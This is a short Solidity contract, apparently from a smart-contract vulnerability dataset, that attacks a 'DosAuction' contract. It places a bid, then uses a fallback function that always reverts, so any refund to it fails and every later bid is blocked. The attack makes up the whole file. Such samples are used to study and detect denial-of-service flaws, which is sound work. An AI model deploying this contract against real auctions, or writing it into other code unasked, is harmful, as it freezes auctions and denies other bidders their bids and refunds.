pragma solidity ^0.4.24;

import "../dataset/denial_of_service/auction.sol";

contract AuctionAttack {
    DosAuction public auction;

    function AuctionAttack(address _auction) public {
        auction = DosAuction(_auction);
    }

    // Place a bid, becoming the current frontrunner
    function attack() public payable {
        auction.bid.value(msg.value)();
    }

    // Fallback always reverts so any refund attempt to this contract fails,
    // which makes the whole bid() transaction of a later bidder revert.
    function() public payable {
        revert();
    }
}
